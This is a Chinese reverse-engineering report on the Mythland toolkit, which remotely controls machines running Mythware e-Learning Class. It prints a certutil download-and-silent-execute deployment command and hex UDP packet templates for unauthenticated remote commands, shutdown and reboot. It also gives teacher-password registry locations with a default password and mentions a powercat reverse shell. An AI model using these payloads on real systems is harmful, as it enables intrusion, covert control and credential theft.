# Mythland_Release_V1.5 逆向分析报告

> 静态分析日期：2026-12-05
> 目标目录：`D:\MyGitProjects\JiYuKiller\_src\mythland\Mythland_Release_V1.5\`
> 方法：PE 结构解析（pefile）、字符串挖掘（ASCII/UTF-16）、.NET 元数据手工解析（#~/#Strings/#US/#Blob）、portable PDB 符号提取、单文件 bundle 格式逆向、外部源码交叉印证。
> 中间产物位于 `D:\MyGitProjects\JiYuKiller\_analysis\work-re\`（解包出的 `bundle\` 目录、`str_*.txt` 字符串库、`md_*.txt` 元数据导出）。

---

## 0. 文件总览

| 文件 | 大小 | 类型 | 结论 |
|---|---|---|---|
| Mythland.Control.exe | 88,270,739 | .NET 10 WPF 单文件发布 | 教师端控制台（带 PDB 符号，未混淆） |
| agent.exe | 7,009,792 | Go 1.26.1 原生 PE | 学生端被控 Agent |
| JCC.exe | 5,805,150 | PyInstaller 打包 Python | 命令执行/进程终结辅助组件 |
| JiYuTrainer.exe | 4,729,856 | MSVC C++ + Sciter UI + libcurl | 极域学生端"捣乱器"（开源同源） |
| config.exe | 1,863,762 | MinGW GCC 4.8.1 C++ | Agent 目标 IP 配置工具 |
| tool\ntsd.exe | 31,744 | Windows 调试器 | 官方 ntsd，无需分析 |

---

## 1. Mythland.Control.exe —— .NET 教师端控制台

### 1.1 PE / Bundle 结构

- 主体为 **.NET 10 单文件发布（single-file bundle）**，非普通托管 PE：宿主为约 10 MB 的 coreclr superhost（内嵌 `coreclr.dll`/`hostpolicy`，字符串证据：`corehost_resolve_component_dependencies`@0x726C20、`clr_libhost`@0x726F78、`singlefilehost.pdb`@0x770C80）。
- **Bundle 布局**（已验证）：

```
[host PE    : 0x00000000 – 0x009AB200]     (native host, 内含 coreclr/hostpolicy)
[数据区     : 压缩或明文的应用文件, 逐个拼接]
[deps.json  : 0x05420497, 35581 字节, 明文]
[manifest   : 0x05428F94, 头 = {u32 major=6; u32 minor=0; u32 files=385; u8 idlen=12; id="RwYHhwo9Bz6b"}]
[EOF        : 0x0542E793 = 88,270,739]
```

- **Manifest 条目两种排布**：
  - 尾段条目（卫星资源、Wpf.Ui 等 300+ 条）：`{i64 off; i64 unc_len; i64 com_len; u8 type; u8 pathlen; char path[pathlen]}`（type 1=assembly, 3=deps_json）。
  - 头段条目（运行时程序集）：`{u8 type; u8 pathlen; char path[pathlen]; i64 off; i64 unc_len; i64 com_len}`。
- **三大特殊文件**（已从 0x9AC000 起手工提取，位于 `work-re\bundle\`）：
  - `Mythland.Control.dll`：off=0x009AC000，20,709,376 字节，**明文未压缩**。PE32+（0x20B）/x64，chars=0x22（EXE 标志），仅 2 节（.text 20 MB + .rsrc 170 KB）——超大 .text 说明内嵌了部署用的 agent/JCC 等 blob。
  - `Mythland.Control.deps.json`：off=0x05420497，35581 字节明文（.NETCoreApp,v10.0/win-x64）。
  - `Mythland.Control.runtimeconfig.json`：off=0x1D70000，527 字节明文（Microsoft.NETCore.App 10.0.5 + Microsoft.WindowsDesktop.App 10.0.5）。
- 其余条目为 **raw-deflate 压缩**（zlib windowBits=-15），已成功解出 323 项（System.Private.CoreLib.dll 16 MB、Wpf.Ui.dll 6.5 MB 等）。

### 1.2 PDB 符号（portable PDB）

`Mythland.Control.pdb` 为 portable PDB（#Pdb/#Strings/#GUID/#Blob 流）。关键符号证据：

- 项目 `Mythland.Control`，**C# WPF**（Wpf.Ui），`net10.0-windows/win-x64/Release`。
- Roslyn 5.3.0-2.26153.122，runtime 10.0.5，language-version 14.0。
- 源文件：`Agent.cs`、`Protocol.cs`、`TcpServer.cs`、`AgentNameManager.cs`、`BackgroundManager.cs`、`App.xaml.cs`、`AssemblyInfo.cs`；窗体：`MainWindow/DeployWindow/SettingsWindow/KillProcessDialog/AgentDetailWindow/AgentThumbnailControl/AgentThumbnailGrid`（各含 .xaml/.xaml.cs/.g.cs）。
- 局部变量名（协议/功能线索）：`jccPath1/agentPath1/jccPath2/agentPath2`（双路径部署）、`startIP/endIP/baseIP/localIP/ipBytes`（IP 段扫描）、`controlPort/httpPort`、`fileData/logData/screenData/procResp/cmdResp/fileResp`、`seenPids`、`oldAgents/newAgents`、`selectedCount`、`jiyuTrainerPath`、`hasJiyuTrainer`、`resourceLocater`、`agentUrl`、`timeout`、`broadcast`。
- using：System.Net.Sockets、System.Text.Json(.Serialization)、System.Windows.Media.Imaging、System.Diagnostics、System.Collections.Concurrent。

### 1.3 元数据解析（#~ 表）

> 注：该程序集 #~ 头 major=2（非标准值 1），行宽按标准 2 字节索引解析后与全部锚点（MainWindow/DeployWindow/App/Protocol/TcpServer/'<Module>'）精确对齐，故采用标准行宽。解析脚本 `work-re\md_parse2.py`，导出 `md_typedefs.txt / md_methods.txt / md_memberrefs.txt / md_fields.txt / md_manifestres.txt / md_constants.txt` 等。

- 表统计：TypeDef=86, MethodDef=556, Field=433, TypeRef=236, MemberRef=491, Param=410, CustomAttribute=913, AssemblyRef=22, ManifestResource=1（Mythland.Control.g.resources，WPF XAML 资源）。
- 核心类型（td#）：

| td# | 类型 | 说明 |
|---|---|---|
| 5 | Agent | 被控端模型：_agentID/_hostname/_username/_os/_ip/_mac/_studentID/_status/_cpuUsage/_memUsage/_lastHeartbeat/_isConnected/_isSelected/_thumbnail + Client/Stream + 事件 OnCommandResponse/OnFileListResponse/OnProcessListResponse/OnScreenData/OnFileData/OnLogData/OnDisconnected |
| 6 | AgentDetailWindow | 单机控制面板：btnSendCommand/btnSendMessage/btnFileList/btnUploadFile/btnProcessList/btnScreenStart/btnScreenStop/btnViewLog/btnOpenURL + txtConsole/txtCommand/chkEnableControl/btnFullScreen/imgScreen/lstFiles/lstProcesses + _screenWidth/_screenHeight/_currentDirectory/_pendingSavePath/_isFullScreen |
| 7 | AgentNameManager | 主机名管理（_nameIniPath） |
| 11 | BackgroundManager | 9 张背景壁纸（liquid_silk） |
| 12 | DeployWindow | 部署窗：_httpListener/_agentPath/_jccPath + cbLocalIP/txtHttpPort/txtTargetRange/txtControlPort/txtPingTimeout/rbHide/rbShow/btnStartHttpServer/btnStopHttpServer/btnTestShell/btnStartDeploy/btnStopDeploy/badgeServerStatus/progress/txtLog |
| 13 | KillProcessDialog | rbTaskkill（KillMethod 单选） |
| 14 | MainWindow | 主窗：_server/_agents + txtPort/btnStartServer/btnStopServer/btnDeployAgents/btnSendCommand/btnSendMessage/btnSendFile/btnSettings/agentThumbnailGrid/txtConsole/txtStatus/txtAgentCount/txtSelectedCount |
| 15 | Protocol | 静态协议常量类 |
| 16–36 | 消息模型类 | 见 §7 |
| 38 | SettingsManager | _settingsIniPath = `settings.ini` |
| 39 | TcpServer | _listener/_cts/_agents + OnAgentConnected/OnAgentDisconnected/OnLog + IsRunning/Port |
| 62 | KillMethod | enum { Taskkill = 4 } |

- 异步状态机（功能确认）：`<btnStartServer_Click>d__6`、`<HandleClientAsync>d__23`、`<ProcessMessageAsync>d__24`、`<StartAsync>d__21`、`<btnStartDeploy_Click>d__19`、`<btnTestShell_Click>d__18`、`<ExecuteJccCommand>d__21`、`<PingIP>d__22`、`<KillProcess>d__36`、`<KillProcessTaskkill>d__37`、`<SendMessage>d__94`。

### 1.4 关键字符串（#US 堆 / 明文区）

```
certutil -urlcache -split -f " + "--USERPROFILE--\Documents\agent.exe >nul 2>&1"   ← agent 下载执行
"..\..\..\..\agent\bin\agent.exe"                                                  ← 开发路径(agent 来源)
"..\..\..\..\agent\control\Mythland.Control\bin\Debug\net10.0-windows\JCC.exe"     ← JCC 开发路径
taskkill /F /PID "           ← 进程终结命令
msg * /time:30 "             ← Windows 广播消息
ping "  +  " -c "            ← 存活探测
"echo test"                  ← Shell 测试
settings.ini / name.ini      ← 配置文件
studentmain / studentmain.exe / jiyutrainer / jiyutrainer.exe   ← 目标进程识别
"ShellKey"                   ← 未知(注册表/配置键)
application/octet-stream     ← HTTP 文件服务 MIME
"404 Not Found: "            ← 部署 HTTP 服务器
"Server started on port " / "Agent registered: " / "New connection from " / "Welcome!"
background/resized-liquid_silk_v0X_5120_2880.png ×9
"[屏幕控制] 已启用/已禁用/全屏/move/down/up"    ← 屏幕监控 UI
"[开始屏幕监控] " / "[停止屏幕监控] "           ← 日志文本 @0x9ADB86/0x9ADB9A
```

### 1.5 功能模块推断

1. **控制台/TCP 服务**（TcpServer+MainWindow）：监听自定义端口，接受 agent 回连，JSON 消息收发（System.Text.Json），多 agent 网格监控。
2. **部署模块**（DeployWindow）：在目标机开 HTTP 服务器（certutil 下载 agent.exe 到 Documents 并静默执行），支持 IP 段扫描 + ping 存活探测 + 超时控制；同时部署 JCC.exe。
3. **屏幕监控**：屏幕帧（ScreenData{Width,Height,Data}）、键鼠事件（MouseEvent/KeyEvent）、全屏模式。
4. **文件传输**：浏览（FileList）、上传、下载、分片（FileTransfer{Offset,Done}）。
5. **进程管理**：枚举（ProcessList）、杀进程（taskkill /F /PID，KillMethod.Taskkill=4）、JCC 命令执行。
6. **命令执行**：远程 cmd（CmdRequest/CmdResponse）。
7. **广播**：MsgTypeBroadcast → `msg * /time:30`。
8. **断外网**：MsgTypeWanDisable/Enable（agent 侧防火墙规则）。
9. **日志**：远程日志回传/清空。
10. **打开 URL**、**网络状态**上报。
11. **极域联动**：检测 studentmain.exe/jiyutrainer.exe（#US 中同时出现）。

---

## 2. agent.exe —— Go 学生端 Agent

- **Go 1.26.1** 原生 PE（`go1.26.1` 版本串）。7,009,792 字节。
- 消息反序列化（`encoding/json`）支持类型：**KeyEvent / FileList / ScreenStart / ProcessKill**（字符串 "Failed to unmarshal KeyEvent: %v" 等）——与控制端消息类一一对应。
- 功能字符串（ASCII grep，格式串含 %v/%s/%d）：
  - 生命周期：`Agent started, watching config...` / `Stopping agent...` / `Connection closed` / `Connection failed: %v, retrying in 5s...`（**重连间隔 5 秒**）。
  - 心跳：`Heartbeat send failed: %v`。
  - 进程：`Listing processes` / `Failed to list processes: %v`。
  - 文件：`File received: %s (%d bytes)` / `Failed to create file: %v` / `Failed to write file: %v` / `Failed to list directory: %v` / `Desktop directory not found: %s`。
  - 屏幕：`Screen capture failed: %v` / `Image encoding failed: %v`。
  - 命令：`Creating command executor` / `exec: killing Cmd`。
  - URL：`Opening URL requested: %s`。
  - 断外网：`Internet check passed: %s` / `http://www.baidu.com`（连通性探测）/ `WAN already disabled` / `Disabling WAN - blocking public internet access...` / `Firewall rules added - LAN allowed, WAN blocked` / `WAN disabled - only LAN traffic allowed` / 防火墙规则名 **`Mythland_Block_All_In`**。
  - 网络状态：`Failed to send network status: %v`。
  - 配置：`Config tool not found: %s` / `Config file not found: %s` / `Error: Server address is required, use -server flag`（启动参数 `-server <ip>`）。
- **工作流**：启动读配置（config 工具写目标 IP）→ 若未配置则退出提示 → 连 TCP 控制端 → 注册（RegisterRequest JSON）→ 心跳 → 等待 JSON 指令 → 执行（屏幕/文件/进程/命令/断网/URL）→ 断线 5 秒重连。

---

## 3. JCC.exe —— Python 命令执行组件

- **PyInstaller 打包的 Python 程序**（特征串 `Cannot open PyInstaller archive from executable`，5,805,150 字节，含 Python runtime）。
- 定位证据：Control.exe 的 #US 中有开发路径 `..\..\..\..\agent\control\Mythland.Control\bin\Debug\net10.0-windows\JCC.exe`；DeployWindow 同时部署 `_jccPath`；Control 有方法 `ExecuteJccCommand`、`KillProcessTaskkill`（KillMethod.Taskkill=4）。
- **功能推断**：与控制端协作用于远程命令执行/进程终结的辅助工具（配合 agent，或独立运行接受命令）。其 PyInstaller 归档 TOC 未在本轮提取（时间预算限制），后续可用 pyinstxtractor 直接解出内嵌 Python 字节码。
- ASCII 字符串库：`work-re\str_JCC.txt`（66,129 条）。

---

## 4. JiYuTrainer.exe —— 极域学生端对抗工具

- **MSVC C++（Release，无壳）+ Sciter HTML UI + libcurl**，v1.7.6.0515 ©2021。与 GitHub `imengyu/JiYuTrainer` 同源。
- PE：6 节（.text 0x7BA08 / .rdata / .data / .rsrc 0x3D8BE8 / .reloc / 末节 0x483000 RWX）；导入：WS2_32（recvfrom/WSAIoctl）、ADVAPI32（Reg*、CryptAcquireContextW/CryptImportKey/CryptCreateHash、OpenSCManager/CreateService/ControlService/DeleteService、AdjustTokenPrivileges）、IPHLPAPI（GetExtendedTcpTable/SendARP）、USER32（ExitWindowsEx/RegisterHotKey/CallNextHookEx）、dbghelp（MiniDumpWriteDump）。
- 函数符号（RTTI + 源路径，ASCII 偏移）：`JyUdpAttack::CheckStudentMainTCPPortThread`@0x8A3BD、源 `D:\Programming\WinProjects\JiYuTrainer\JiYuTrainer\JyUdpAttack.cpp`@0x8A413；`TrainerWorkerInternal::ReadTopDomanPassword`@0x8DD53 / `LocateStudentMainLocation`@0x8E173（TrainerWorker.cpp）；`MRegForceDeleteServiceRegkey`（RegHlp.cpp）；`MUnloadKernelDriver`；`JTAppInternal::InstallSciter/InstallResFile/RunInternal`；`AttackWindow`（sciter::host）。

### 4.1 极域密码读取链（UTF-16 串，偏移为文件偏移）

```
1) 教师端密码：HKLM\SOFTWARE\TopDomain\e-Learning Class Standard\1.00   @0x8DC38
               HKLM\SOFTWARE\Wow6432Node\TopDomain\e-Learning Class Standard\1.00  @0x8DCB8
   值名：UninstallPasswd     @0x8DC14
   默认：Passwd[123456]      @0x8DD1C   ← 极域默认教师密码 123456
   读取函数：MRegReadKeyString64And32（先 64 后 32 视图）
2) 学生端密钥：HKLM\SOFTWARE\TopDomain\e-Learning Class\Student   @0x8DE30
             （+Wow6432Node @0x8DDC0）
   值名：Knock1             @0x8DE88
   解密：UnDecryptJiyuKnock  ("UnDecryptJiyuKnock failed !" @0x8DE98)
3) 学生端路径：卸载信息键 ..\Uninstall\e-Learning Class V6.0 @0x8DFC0/0x8E070
   值名：StudentMainPath @0x8DF5C / DisplayIcon @0x8DFA4
   默认路径：
     C:\Program Files\Mythware\e-Learning Class\StudentMain.exe        @0x8E218
     C:\Program Files (x86)\Mythware\e - Learning Class\StudentMain.exe @0x8E320
     C:\e-Learning Class\StudentMain.exe                                @0x8E3A8
```

### 4.2 驱动与内核对抗

- 自载驱动服务 **`JiYuTrainerDriver`**@0x88888、设备 **`\\.\JKRK`**@0x88BCC（CreateFile 打开）。
- 极域网络过滤驱动 **`TDNetFilter`**（`\\.\TDNetFilter`@0xDDEB4）——极域断网/断屏的底层驱动。
- DeviceIoControl 操作（日志串 @0x8A690–0x8A908，每个后跟常量 `19 95 EF 8B`=0x8BEF9519，全文件 58 处）：
  **CTL_SHUTDOWN / CTL_REBOOT / CTL_KILL_PROCESS / CTL_INITPARAM / CTL_UNINIT / CTL_INITSELFPROTECT / CTL_CLIENT_QUIT**。
- 删服务：`SYSTEM\CurrentControlSet\services\%s`@0x8D138 + RegDeleteTree + `SYSTEM\CurrentControlSet\Enum\Root\LEGACY_%s`@0x8D2C0。
- 注入 hook DLL `yJiYuTrainerHooks.dll`@0x8E8A2（CreateRemoteThread）；"JiYu Trainer Virus Window"@0x8CFA4；"PCHunter"@0x8D7D0/0x8D81A；"mythware_super_password"@0x8F976；"KGS!@#$%"@0x8CF14。

### 4.3 学生端消息协议常量（tiscript 面板）

`hk:reset / immck / algbtop / gbmfull / gbmnofull / gbuntop / gbtop / showhelp / vback / ss:0 / ss2:0 / hk:ckend / hk:path:%s / hk:inipath:%s / hk:ckstat` —— 键盘钩子控制与黑屏/全屏控制指令，通过 UDP 发往学生端。

### 4.4 UDP 攻击页（内置 Sciter 页面）

元素：input_target_ip + btn_scan_ip、input_target_port（**默认 4705**）、input_send_message + btn_send_msg、input_send_cmd + btn_send_cmd、btn_send_shutdown、btn_send_reboot、result_list；页脚链接 `https://github.com/ht0Ruial/Jiyu_udp_attack`。攻击实现即该仓库逻辑（§8）。

### 4.5 CheckStudentMainTCPPortThread

查 StudentMain.exe PID → GetExtendedTcpTable 枚举该 PID 监听端口（日志 `[CheckStudentMainTCPPortThread] StudentMainPid is : %d`@0x8A340–0x8A5A0）——用于发现学生端 UDP/TCP 端口（极域端口并非固定 4705，按实例变化）。

---

## 5. config.exe —— Agent 配置工具

- **MinGW-w64 GCC 4.8.1 (tdm64-2) 静态链接 C++**，1,863,762 字节；libstdc++ 模板串占绝大多数。
- 自定义符号：源文件 **config.cpp**（str_config.txt:10649）、符号 **TargetIp**（str_config.txt:8128）。
- **功能推断**：设置 agent 连接的目标 IP（写入 agent 配置文件），对应 agent.exe 启动时"Config file not found / -server"逻辑。无网络行为、无混淆、无持久化逻辑（未发现服务/自启动串）。

---

## 6. 协议总览

### 6.1 拓扑

```
Mythland.Control.exe (教师/控制端, WPF)
   │  TCP 监听 (txtPort)
   │  ▲ 注册/心跳/数据回传        ▼ 指令下发
agent.exe (学生端, Go)          JCC.exe (辅助执行)
   │
   └─ 极域联动: 检测 StudentMain.exe / JiYuTrainer 相关进程
```

### 6.2 消息信封（Control ↔ Agent）

`Message { Type, Length, Payload }`，Type 为单字节消息码（Protocol 类常量，#Blob 常量区 0x10B9 起，值字节存储；证据：md_constants.txt）：

| 常量 | 值 | 类别 | 方向 |
|---|---|---|---|
| MsgTypeRegister | **0x01** | 注册 | → |
| MsgTypeHeartbeat | **0x02** | 心跳 | → |
| MsgTypeCmdExec | **0x10** | 执行命令 | ← |
| MsgTypeCmdOutput | **0x11** | 命令输出 | → |
| MsgTypeScreenStart | **0x20** | 开始屏幕流 | ← |
| MsgTypeScreenStop | **0x21** | 停止屏幕流 | ← |
| MsgTypeScreenData | **0x22** | 屏幕帧 | → |
| MsgTypeMouseEvent | **0x23** | 鼠标事件 | ← |
| MsgTypeKeyEvent | **0x24** | 键盘事件 | ← |
| MsgTypeFileList | **0x30** | 列目录 | ← |
| MsgTypeFileDownload | **0x31** | 下载请求 | ← |
| MsgTypeFileUpload | **0x32** | 上传请求 | ← |
| MsgTypeFileData | **0x33** | 文件数据 | 双向 |
| MsgTypeProcessList | **0x40** | 进程列表 | ← |
| MsgTypeProcessKill | **0x41** | 杀进程 | ← |
| MsgTypeBroadcast | **0x50** | 广播消息 | ← |
| MsgTypeWanDisable | **0x60** | 断外网 | ← |
| MsgTypeWanEnable | **0x61** | 恢复外网 | ← |
| MsgTypeLogRequest | **0x70** | 请求日志 | ← |
| MsgTypeLogData | **0x71** | 日志数据 | → |
| MsgTypeLogClear | **0x72** | 清日志 | ← |
| MsgTypeOpenURL | **0x80** | 打开 URL | ← |
| MsgTypeNetworkStatus | **0x81** | 网络状态上报 | → |

### 6.3 消息体 JSON Schema（类字段，md_class_fields.txt）

```
RegisterRequest{Hostname, Username, OS, IP, MAC, AgentID, StudentID}
RegisterResponse{Success, Message}
Heartbeat{AgentID, Status, CPUUsage, MemUsage}
CmdRequest{AgentID, Command}
CmdResponse{AgentID, Output, Error}
ScreenConfig{AgentID, FPS, Quality}
ScreenData{AgentID, Width, Height, Data}
FileInfo{Name, Path, IsDir, Size}
FileListResponse{AgentID, Path, Files, Error}
ProcessInfo{PID, Name, CPU, Memory, Path}
ProcessListResponse{AgentID, Processes}
ProcessKillRequest{AgentID, PID}
MouseEvent{AgentID, Type, X, Y, Button}
KeyEvent{AgentID, Type, KeyCode, ScanCode}
FileTransfer{AgentID, FilePath, TargetPath, TotalSize, Offset, Data, Done}
FileRequest{AgentID, Path}
LogRequest{AgentID, Lines}
LogData{AgentID, Content, Size, Error}
OpenURLRequest{AgentID, URL}
NetworkStatusReport{AgentID, HasInternet, WANDisabled, TestTime}
```

### 6.4 屏幕帧

- 编码：**JPEG**（agent 侧 Go `image/jpeg` 编码，字符串 `Image encoding failed`；控制端 WPF 用 `System.Windows.Media.Imaging` 解码，`_screenWidth/_screenHeight` 由 ScreenData.Width/Height 提供）。
- 流程：Control 发 ScreenConfig{FPS,Quality} → agent 周期截屏编码 → ScreenData 帧回传 → 控制端 imgScreen 显示；鼠标/键盘事件经 MouseEvent/KeyEvent 下发回放（Fullscreen 模式 + "[屏幕控制] 已启用"）。
- 传输层：**TCP**（TcpServer，与命令同信道，Message.Length 定界分帧）。

### 6.5 部署工作流（DeployWindow）

1. 控制端起 HTTP 服务（txtHttpPort，默认 **9000**——Param 默认值常量 20/50/100/**9000**，blob@0x10FB）。
2. 目标机（IP 段 startIP–endIP）被 Ping 探测存活（`ping -c`）。
3. 执行 `certutil -urlcache -split -f "http://<控制端>:<httpPort>/agent.exe >nul 2>&1` 下载到 `%USERPROFILE%\Documents\agent.exe`，静默执行（`-s` 静默 / rbHide 隐藏窗口）。
4. agent 启动后按 config（config.exe 写入的 TargetIp）或注册逻辑回连控制端 TCP 端口。
5. 控制端面板获得 Agent 卡片（主机名/IP/MAC/OS/CPU/内存/缩略图），可发命令/消息/文件/屏幕监控/杀进程/断网。

---

## 7. 极域（Mythware e-Learning Class）UDP 攻击 Payload

> 证据：JiYuTrainer.exe 内置页面链接的 ht0Ruial/Jiyu_udp_attack 仓库源码（与二进制 `JyUdpAttack` 模块对应），用于还原二进制中的 payload 常量。**学生端 UDP 端口默认 4705，无认证**，收到即执行。

### 7.1 公共头（4 个模板通用）

```
偏移 0x00: 44 4D 4F 43 00 00 01 00     ← "DMOC" 魔数 + 版本
偏移 0x08: <u32 LE 包总长>
偏移 0x0C: <16 字节变体块>             ← 每模板不同（疑似会话/校验字段）
偏移 0x1C: 20 4E 00 00                ← 固定
偏移 0x20: <u32 本地 IP, LE>           ← 如 C0 A8 50 81 = 192.168.80.129
偏移 0x24: <u32 LE = 包长-0x39> ×2
偏移 0x2C: <标志/长度字段，模板相关>
偏移 0x34 起: 负载
```

### 7.2 模板 1：发消息（-msg，926 字节）

```hexdump
44 4D 4F 43 00 00 01 00 | 9E 03 00 00 | 10 41 AF FB A0 E7 52 40 91 DC 27 A3 B6 F9 29 2E
20 4E 00 00 | C0 A8 50 81 | 91 03 00 00 | 91 03 00 00 | 00 08 00 00 | 00 00 00 00 | 05 00 00 00
00×28 ...                                ← 消息从偏移 0x38(56) 起，UTF-16LE
```
- 消息文本 **UTF-16LE 写入偏移 56** 起。

### 7.3 模板 2：执行命令（-c，878 字节）

```hexdump
44 4D 4F 43 00 00 01 00 | 6E 03 00 00 | 5B 68 2B 25 6F 61 64 4D A7 92 F0 47 00 C5 A4 0E
20 4E 00 00 | C0 A8 64 86 | 61 03 00 00 | 61 03 00 00 | 00 02 00 00 | 00 00 00 00 | 0F 00 00 00
01 00 00 00 | "C:\Windows\system32\cmd.exe" (UTF-16LE)
...                                        ← 命令从偏移 0x242(578) 起，UTF-16LE，前置 "/c "
```
- 命令 **UTF-16LE 写入偏移 578** 起，模板内已含 UTF-16LE `/c `（`2F 00 63 00 20 00`）。

### 7.4 模板 3/4：重启（-r）/ 关机（-s，各 554 字节）

```hexdump
44 4D 4F 43 00 00 01 00 | 2A 02 00 00 | <16B 变体块>
20 4E 00 00 | C0 A8 50 81 | 1D 02 00 00 | 1D 02 00 00 | 00 02 00 00 | 00 00 00 00
13 00 00 10 | 0F 00 00 00 | 01 00 00 00 | 00 00 00 00 | <UTF-16LE 中文提示> | 02 30 | 00×n
01 00 00 00 | 01 00 00 00 | 00 00 00 00 | 00 00
```
- 重启变体块（0x0C）：`BF 40 22 4E 57 2D 3E 4F 9B 6F C1 8D E1 EB 4F 62`；偏移 0x34=**13** 00 00 10。
- 关机变体块（0x0C）：`C8 E3 97 FD C0 B5 9F 45 87 72 05 BD 4E 46 A8 96`；偏移 0x34=**14** 00 00 10。

### 7.5 附带功能（同源码）

- `-e g`：tasklist 找 `Student*` 进程 PID → netstat 枚举其监听端口（**学生端端口按实例可变**）。
- `-e break / continue`：`netsh advfirewall firewall set rule name="StudentMain.exe" new action=block/allow`（断/复屏幕控制）+ 启停 MpsSvc。
- `-e nc`：下载 powercat 反弹 shell。
- 中文编码：format_b4_send 将 UTF-16 码元按小端字节序展开（>0xFF 拆高低字节）。

---

## 8. 教师密码存储（极域/Mythware）

| 项 | 位置 | 说明 |
|---|---|---|
| 教师密码 | `HKLM\SOFTWARE\TopDomain\e-Learning Class Standard\1.00`（+Wow6432Node）值 `UninstallPasswd` | 加密存储；默认密码 **123456**（占位串 "Passwd[123456]"） |
| 学生端密钥 | `HKLM\SOFTWARE\TopDomain\e-Learning Class\Student`（+Wow6432Node）值 **`Knock1`** | 解密算法 `UnDecryptJiyuKnock`（JiYuTrainer 内实现，knock 序列反解） |
| 学生端路径 | `HKLM\...\Uninstall\e-Learning Class V6.0` 值 `StudentMainPath`/`DisplayIcon` | 默认 `C:\Program Files\Mythware\e-Learning Class\StudentMain.exe`、`C:\e-Learning Class\StudentMain.exe` |
| 学生端主进程 | StudentMain.exe | 监听 UDP（默认 4705）+ 教师端 TCP 屏幕流端口（按实例分配） |
| 网络过滤驱动 | `TDNetFilter`（`\\.\TDNetFilter`） | 极域断网/断屏底层 |

---

## 9. 假教师端 / agent 工作流（综合）

**假教师端路径**（JiYuTrainer 方式）：直接向学生端 UDP 4705 发 §7 payload（发消息/执行命令/关机/重启），无需教师端；教师密码经 `UninstallPasswd` + `UnDecryptJiyuKnock(Knock1)` 解密可用于登录真实教师端。

**agent 方式**（Mythland 体系）：
1. config.exe 配置 TargetIp（控制端地址）；
2. agent.exe `-server <ip>` 或读配置 → TCP 连控制端 → 发 RegisterRequest{主机名/用户名/OS/IP/MAC}；
3. 每周期发 Heartbeat{Status, CPUUsage, MemUsage}；
4. 控制端（Mythland.Control.exe）对 Agent 发指令：命令执行（0x10）、屏幕监控（0x20/0x21/0x22 + 0x23/0x24）、文件浏览/传（0x30–0x33）、进程（0x40/0x41，taskkill /F /PID 或 JCC 执行）、广播（0x50，msg * /time:30）、断外网（0x60，防火墙规则 Mythland_Block_All_In）、日志（0x70–0x72）、URL（0x80）；
5. 部署面：DeployWindow 用 HTTP + certutil 把 agent.exe/JCC.exe 投递到 IP 段内所有存活主机并静默执行。

---

## 10. 开发要点（命脉清单）

1. **极域 UDP 端口**：默认 4705（可变，用 `-e g` 逻辑按 StudentMain PID 枚举）。
2. **UDP payload**：DMOC 魔数 + u32 长度 + 16B 会话块 + `20 4E 00 00` + IP + 长度对；消息@56、命令@578（UTF-16LE，cmd.exe /c）。
3. **教师密码**：`HKLM\SOFTWARE\TopDomain\e-Learning Class Standard\1.00\UninstallPasswd`，默认 123456；Knock1+UnDecryptJiyuKnock。
4. **TCP 屏流**：JSON 信封（Type/Length/Payload），ScreenData 帧为 JPEG；键鼠事件编码为 KeyEvent{Type,KeyCode,ScanCode}/MouseEvent{Type,X,Y,Button} JSON。
5. **agent 控制端口**：自定义 TCP（控制端 UI 可配）；消息码见 §6.2 表。
6. **进程对抗**：StudentMain.exe、JiYuTrainerDriver(\\.\JKRK)、TDNetFilter(\\.\TDNetFilter)、yJiYuTrainerHooks.dll 注入、PCHunter 检测、反黑屏窗口 "JiYu Trainer Virus Window"。
7. **命令模板**：`taskkill /F /PID <pid>`、`msg * /time:30 <文本>`、`certutil -urlcache -split -f <url> >nul 2>&1`。
8. **默认参数**：部署 HTTP 端口 9000、agent 重连 5s、心跳周期（Param 默认 20/50/100——20s 或 50s 心跳，待动态确认）。

---

## 11. 证据索引

| 结论 | 证据 |
|---|---|
| Control 为 .NET10 WPF 单文件 | bundle manifest@0x05428F94、deps.json@0x05420497、portable PDB 符号 |
| 消息码表 | Mythland.Control.dll #~ Constant 表（blob 0x10B9–0x10FB，md_constants.txt） |
| 消息 JSON 字段 | #~ TypeDef/Field 解析（md_class_fields.txt） |
| 部署链 certutil | #US 字符串 "certutil -urlcache -split -f " |
| agent=Go 功能集 | agent.exe ASCII 格式串（grep，含 5s 重连、Mythland_Block_All_In、baidu.com） |
| JiYuTrainer 密码链 | UTF-16 串@0x8DC14–0x8E3A8（str_JiYuTrainer_u16.txt） |
| 驱动 IOCTL | DeviceIoControl 日志串@0x8A690–0x8A908、服务名@0x88888、\\.\JKRK@0x88BCC |
| UDP payload 模板 | ht0Ruial/Jiyu_udp_attack 源码（JiYuTrainer 内置页面出处） |
| 极域默认密码 123456 | "Passwd[123456]"@0x8DD1C |
| config=MinGW C++ | config.cpp@str_config.txt:10649、TargetIp@8128 |
